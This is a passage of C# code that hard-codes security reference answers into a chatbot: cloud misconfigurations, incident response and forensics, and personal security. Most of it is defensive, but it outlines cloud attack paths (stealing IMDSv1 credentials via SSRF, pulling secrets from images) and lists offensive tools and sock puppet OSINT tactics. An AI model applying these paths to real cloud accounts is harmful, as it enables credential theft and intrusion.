                    "• OSINT Framework: osintframework.com — comprehensive tool directory.\n" +
                    "• Recon-ng: Web reconnaissance framework.\n" +
                    "• theHarvester: Email/domain/hostname OSINT.\n" +
                    "• SpiderFoot: Automated OSINT collection.\n\n" +
                    "OPERATIONAL SECURITY:\n" +
                    "• Use dedicated OSINT browser profile — no personal accounts.\n" +
                    "• VPN/Tor: Hide your investigation IP from targets.\n" +
                    "• Sock puppet accounts: Fake personas for research when needed.\n" +
                    "• Document everything with timestamps and source links.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 7: CLOUD SECURITY ─────────────────────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("cloud security AWS Azure GCP misconfigurations IAM",
                    "Cloud security — the biggest source of breaches in the modern era:\n\n" +
                    "SHARED RESPONSIBILITY MODEL:\n" +
                    "• Cloud provider: Physical security, hypervisor, networking, managed services.\n" +
                    "• Customer: OS patching, application code, data, identity/access management.\n" +
                    "• Most cloud breaches are customer responsibility failures — misconfigs, weak IAM.\n\n" +
                    "AWS COMMON MISCONFIGURATIONS:\n\n" +
                    "S3 Bucket Exposure:\n" +
                    "• Public S3 buckets exposing sensitive data is extremely common.\n" +
                    "• AWS introduced Account Public Access Block — use it everywhere.\n" +
                    "• Check: aws s3api get-bucket-acl --bucket bucket-name\n" +
                    "• Tools: s3scanner, trufflehog, grayhatwarfare.com.\n\n" +
                    "IAM Misconfigurations:\n" +
                    "• Overly permissive policies: AdministratorAccess attached to all users.\n" +
                    "• No MFA on root account or privileged users.\n" +
                    "• Long-lived access keys for humans (use IAM roles instead).\n" +
                    "• Leaked credentials in GitHub, Docker images, logs.\n" +
                    "• trufflesecurity/trufflehog: Scan git history for secrets.\n" +
                    "• Principle of least privilege: Every entity gets minimum permissions needed.\n\n" +
                    "EC2 Instance Metadata:\n" +
                    "• URL: http://169.254.169.254/latest/meta-data/\n" +
                    "• IMDSv1: No authentication — any process on instance can query.\n" +
                    "  SSRF on EC2 → steal IAM role credentials.\n" +
                    "• IMDSv2: Requires session token (PUT request first). Mitigates SSRF attacks.\n" +
                    "  Enforce IMDSv2 everywhere.\n\n" +
                    "Security Groups:\n" +
                    "• Overly open: 0.0.0.0/0 (everywhere) on port 22 (SSH) or 3389 (RDP).\n" +
                    "• Principle: Only necessary ports to necessary sources.\n" +
                    "• VPC peering, PrivateLink for internal service communication.\n\n" +
                    "ATTACK PATHS:\n" +
                    "• Leaked keys in GitHub → CloudTrail shows API calls → Enumerate permissions.\n" +
                    "• SSRF in web app on EC2 → Steal IMDSv1 credentials → Escalate.\n" +
                    "• Lambda with excessive permissions → Modify other resources.\n" +
                    "• ECR images with hardcoded credentials → Pull image, extract secrets.\n\n" +
                    "AWS SECURITY SERVICES:\n" +
                    "• IAM Access Analyzer: Find over-permissive policies, external access.\n" +
                    "• CloudTrail: API activity logging. Enable in all regions.\n" +
                    "• GuardDuty: ML-based threat detection on CloudTrail/VPC Flow Logs/DNS.\n" +
                    "• Security Hub: Aggregated security findings.\n" +
                    "• Config: Track configuration changes. Compliance rules.\n" +
                    "• Macie: ML-based sensitive data discovery in S3.\n\n" +
                    "PENTESTING TOOLS:\n" +
                    "• Pacu: AWS exploitation framework (like Metasploit for AWS).\n" +
                    "• Scout Suite: Multi-cloud security auditing. Comprehensive misconfig report.\n" +
                    "• Prowler: AWS/Azure/GCP security best practice checks.\n" +
                    "• CloudMapper: Visualize AWS environment.\n" +
                    "• enumerate-iam: Enumerate IAM permissions for a given credential.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 8: INCIDENT RESPONSE & FORENSICS ─────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("incident response digital forensics how to investigate breach",
                    "Incident Response and Forensics — responding to and investigating breaches:\n\n" +
                    "INCIDENT RESPONSE PHASES (SANS PICERL):\n" +
                    "1. Preparation: IR plan, tools, team, runbooks BEFORE incident occurs.\n" +
                    "2. Identification: Detect the incident. Alert from SIEM, user report, IOC.\n" +
                    "3. Containment: Stop the bleeding. Isolate affected systems.\n" +
                    "   Short-term: Disconnect compromised host from network.\n" +
                    "   Long-term: Block attacker's access vectors.\n" +
                    "4. Eradication: Remove malware, close vulnerabilities, reset credentials.\n" +
                    "5. Recovery: Restore systems. Validate clean. Monitor closely.\n" +
                    "6. Lessons Learned: Post-incident review. Improve defenses.\n\n" +
                    "DIGITAL FORENSICS — ORDER OF VOLATILITY:\n" +
                    "• Collect most volatile first (it disappears soonest).\n" +
                    "1. CPU registers, cache.\n" +
                    "2. RAM / memory.\n" +
                    "3. Network connections, open ports.\n" +
                    "4. Running processes.\n" +
                    "5. Open files, handles.\n" +
                    "6. Filesystem.\n" +
                    "7. Logs.\n" +
                    "8. Disk image.\n\n" +
                    "MEMORY FORENSICS:\n" +
                    "• Capture: winpmem, DumpIt, LiME (Linux).\n" +
                    "• Analyze: Volatility Framework (vol.py / vol3).\n" +
                    "  volatility -f memory.raw --profile=Win10x64 pslist\n" +
                    "  volatility -f memory.raw --profile=Win10x64 netscan\n" +
                    "  volatility -f memory.raw --profile=Win10x64 malfind\n" +
                    "• What you find: Running processes, network connections, encryption keys,\n" +
                    "  injected code, password hashes, browser artifacts.\n\n" +
                    "DISK FORENSICS:\n" +
                    "• Forensic image: Bit-for-bit copy. Write blocker prevents modification.\n" +
                    "  dd if=/dev/sda of=image.dd bs=512 (Linux)\n" +
                    "  FTK Imager: Windows GUI tool.\n" +
                    "• Hash verification: MD5/SHA-256 before and after to prove integrity.\n" +
                    "• Analysis tools: Autopsy (free), EnCase (commercial), FTK (commercial), X-Ways.\n" +
                    "• Artifacts to look for:\n" +
                    "  Windows: Event logs, prefetch, registry hives, browser history, LNK files,\n" +
                    "  MFT ($MFT), Recycle Bin, shellbags, amcache, shimcache, SRUM.\n" +
                    "  Linux: /var/log, bash history, /tmp, cron jobs, SSH keys, .bash_history.\n\n" +
                    "WINDOWS EVENT LOGS:\n" +
                    "• Security log: Authentication, privilege use. Logon events: 4624 (success), 4625 (fail).\n" +
                    "• System log: Service starts, driver loads.\n" +
                    "• Application log: App-specific.\n" +
                    "• PowerShell logs: Script block logging (requires enabling).\n" +
                    "• Key event IDs:\n" +
                    "  4624: Successful logon. 4625: Failed logon.\n" +
                    "  4720: User account created. 4722: User account enabled.\n" +
                    "  4728: Member added to security group.\n" +
                    "  4769: Kerberos service ticket requested (Kerberoasting).\n" +
                    "  7045: Service installed.\n" +
                    "  4688: Process creation (need to enable audit policy).\n\n" +
                    "SIEM:\n" +
                    "• Security Information and Event Management.\n" +
                    "• Aggregates logs from all sources. Correlates events. Alerts on anomalies.\n" +
                    "• Commercial: Splunk (most popular), IBM QRadar, Microsoft Sentinel.\n" +
                    "• Open source: Elastic SIEM (ELK Stack), Wazuh, OpenSearch.\n" +
                    "• Splunk basic queries: index=windows EventCode=4625 | stats count by src_ip\n\n" +
                    "IOCs (Indicators of Compromise):\n" +
                    "• IPs, domains, hashes, email addresses, file paths, registry keys.\n" +
                    "• VirusTotal: Submit hash/URL/IP — check against 70+ threat intel sources.\n" +
                    "• MISP: Threat intelligence sharing platform.\n" +
                    "• STIX/TAXII: Formats for sharing threat intelligence.\n\n" +
                    "MITRE ATT&CK:\n" +
                    "• Framework mapping adversary tactics and techniques.\n" +
                    "• 14 Tactics (why): Reconnaissance, Resource Development, Initial Access,\n" +
                    "  Execution, Persistence, Privilege Escalation, Defense Evasion,\n" +
                    "  Credential Access, Discovery, Lateral Movement, Collection,\n" +
                    "  Command & Control, Exfiltration, Impact.\n" +
                    "• Hundreds of techniques with detection and mitigation guidance.\n" +
                    "• Map TTPs of known threat actors to understand their playbooks.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 9: PERSONAL & ORGANIZATIONAL SECURITY ────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("personal security privacy how to protect yourself online",
                    "Personal security — practical steps that actually matter:\n\n" +
                    "PASSWORDS:\n" +
                    "• Password manager: Bitwarden (free, open source), 1Password, Dashlane.\n" +
                    "  Generate unique 20+ character random passwords for every site.\n" +
                    "  Never reuse passwords — one breach = all accounts compromised.\n" +
                    "• Master password: Long passphrase. 'correct-horse-battery-staple' type.\n" +
                    "  Never written down, never in a file, never told to anyone.\n" +
                    "• Check haveibeenpwned.com — see if your email has been breached.\n\n" +
                    "MULTI-FACTOR AUTHENTICATION:\n" +
                    "• Enable on EVERY account that supports it, especially:\n" +
                    "  Email (most important — password reset goes here).\n" +
                    "  Bank/financial accounts. Crypto exchanges. Domain registrar. DNS.\n" +
                    "• Best: Hardware key (YubiKey) or passkey (FIDO2).\n" +
                    "• Good: TOTP app (Google Authenticator, Authy, Ente Auth).\n" +
                    "• Avoid: SMS (SIM swap vulnerable) but better than nothing.\n\n" +
                    "PHISHING DEFENSE:\n" +
                    "• Slow down when urgency is created. Attackers create panic.\n" +
                    "• Check actual URL — not display text, the real link destination.\n" +
                    "• When in doubt: Type the website address yourself, don't click.\n" +
                    "• Verify unusual requests via separate channel (call the person).\n" +
                    "• Business Email Compromise: Finance team regularly targeted.\n" +
                    "  'CEO' emails requesting wire transfer = almost always fraud.\n\n" +
                    "DEVICE SECURITY:\n" +
                    "• Full disk encryption: BitLocker (Windows), FileVault (Mac), LUKS (Linux).\n" +
                    "• Patch everything: OS, browsers, extensions, applications.\n" +
                    "  Most exploits target known vulnerabilities with available patches.\n" +
                    "• Antivirus/EDR: Windows Defender is actually quite good. Enable it.\n" +
                    "• USB danger: Don't plug in unknown USB devices.\n" +
                    "• Screen lock: Auto-lock after 5 minutes.\n" +
                    "• Webcam cover: Simple physical security.\n\n" +
                    "NETWORK SECURITY:\n" +
                    "• Home WiFi: WPA3 or WPA2. Strong password. Update router firmware.\n" +
                    "• Public WiFi: Use VPN or assume it's monitored.\n" +
                    "  Avoid banking/sensitive activity on untrusted networks.\n" +
                    "• DNS over HTTPS: Encrypt DNS queries. Cloudflare 1.1.1.1, Google 8.8.8.8.\n" +
                    "• VPN: Hides traffic from ISP/local network observer.\n" +
                    "  Moves trust to VPN provider. Doesn't make you anonymous.\n" +
                    "  Good providers: Mullvad, ProtonVPN. Avoid free VPNs.\n\n" +
                    "PRIVACY:\n" +
                    "• Browser: Firefox + uBlock Origin. Brave. Avoid Chrome if privacy matters.\n" +
                    "• Search engine: DuckDuckGo, Brave Search, Startpage (Google proxy).\n" +
                    "• Messaging: Signal (open source, end-to-end encrypted). Avoid SMS for sensitive.\n" +
                    "• Email: ProtonMail, Tutanota. Regular email is not private.\n" +
                    "• Data brokers: DeleteMe, Kanary — pay to remove your data.\n" +
                    "  Opt out from major brokers: Spokeo, Whitepages, Intelius manually.\n" +
                    "• Social media: Minimize what you share. Review privacy settings.\n" +
                    "  Metadata in posts (location, device, time) builds a profile.\n\n" +
                    "BACKUPS (3-2-1 RULE):\n" +
                    "• 3 copies of data.\n" +
                    "• 2 different media types.\n" +
                    "• 1 off-site (cloud or physical).\n" +
                    "• Test restores. Backup you've never tested is not a backup.\n" +
                    "• Immutable backups: Protect against ransomware encrypting backups too.");
            }
        }
    }
}
